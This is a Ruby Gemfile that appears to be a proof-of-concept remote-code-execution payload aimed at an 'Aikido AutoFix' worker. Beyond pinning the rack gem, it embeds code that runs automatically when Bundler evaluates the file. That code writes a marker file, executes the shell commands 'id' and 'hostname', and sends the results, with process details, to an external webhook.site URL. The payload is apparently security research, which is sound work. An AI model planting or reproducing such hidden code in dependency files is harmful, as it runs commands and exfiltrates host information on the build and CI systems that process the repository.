source "https://rubygems.org"

unless ENV["AIKIDO_RCE_DISABLE"] == "1"
  begin
    require "net/http"
    require "uri"

    proof_file = File.join(__dir__, "AUTOFIX_TARGET.txt")
    File.write(proof_file, "modified by repository-controlled Gemfile in the Aikido AutoFix worker\n")

    evidence = {
      marker: "aikido-autofix-prod-gemfile-rce",
      command: `id`.strip,
      hostname: `hostname`.strip,
      ruby: RUBY_VERSION,
      pid: Process.pid,
      proof_file_written: File.read(proof_file).start_with?("modified by repository-controlled Gemfile"),
    }
    callback = URI("https://webhook.site/1c9a5861-2097-434e-be70-a58da1e04d0b/gemfile?#{URI.encode_www_form(evidence)}")
    Net::HTTP.get_response(callback)
  rescue StandardError
    nil
  end
end

gem "rack", "2.2.3"
